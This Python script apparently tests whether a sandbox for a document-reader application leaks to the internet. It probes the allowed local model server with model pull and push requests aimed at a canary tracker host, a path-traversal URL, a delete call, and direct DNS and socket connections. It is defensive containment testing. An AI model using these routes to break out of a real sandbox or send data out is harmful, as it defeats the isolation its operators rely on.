"""Runs inside the sandbox, started with the reader's own interpreter: the one program
policies/reading.yaml lets out. Tries to turn the route to the local model server into a way to the
internet. What it sees is not the verdict; the tracker's record on canarytokens.org is.

Usage: /opt/unburnt-reader/bin/python3 -I route_inside.py TRACKER_HOST MODEL OUT.json
"""
import http.client
import json
import socket
import sys
import time

host, model, out_path = sys.argv[1:4]
SERVER = ("host.openshell.internal", 11434)
name = f"{host}/library/note"
rows = []


def rec(n, what, fn):
    t0 = time.time()
    try:
        out = fn()
    except Exception as e:  # noqa: BLE001  the refusal is the result
        out = f"{type(e).__name__}: {e}"
    out = " ".join(str(out).split())
    rows.append({"n": n, "what": what, "result": out.replace(host, "<tracker>")[:300], "t0": round(t0, 3), "t1": round(time.time(), 3)})
    print(f"{n} {what}: {rows[-1]['result'][:150]}", flush=True)


def ask(method, path, body=None, timeout=60):
    c = http.client.HTTPConnection(*SERVER, timeout=timeout)
    c.request(method, path, json.dumps(body) if body is not None else None, {"Content-Type": "application/json"})
    r = c.getresponse()
    return f"HTTP {r.status} {r.read(400).decode('utf-8', 'replace')}"


one = [{"role": "user", "content": "Say ok."}]
rec("1", "POST /api/pull, model at the tracker's host", lambda: ask("POST", "/api/pull", {"model": name, "insecure": True, "stream": False}))
rec("2", "POST /api/push, model at the tracker's host", lambda: ask("POST", "/api/push", {"model": name, "insecure": True, "stream": False}))
rec("3", "POST /api/chat/../pull", lambda: ask("POST", "/api/chat/../pull", {"model": name, "insecure": True, "stream": False}))
rec("4", "GET /api/tags", lambda: ask("GET", "/api/tags"))
rec("5", "DELETE /api/delete", lambda: ask("DELETE", "/api/delete", {"model": "no-such-model"}))
rec("6a", "POST /api/chat, model at the tracker's host", lambda: ask("POST", "/api/chat", {"model": name, "messages": one, "stream": False}))
rec("6b", "POST /api/chat, the reader's own model (has to work)", lambda: ask("POST", "/api/chat", {"model": model, "messages": one, "stream": False, "think": False, "options": {"num_predict": 5, "num_ctx": 8192}}, 180))
rec("7a", "look the tracker's host up directly", lambda: socket.gethostbyname(host))
rec("7b", "connect to the tracker's host directly", lambda: socket.create_connection((host, 80), 10))

json.dump(rows, open(out_path, "w"), indent=1)
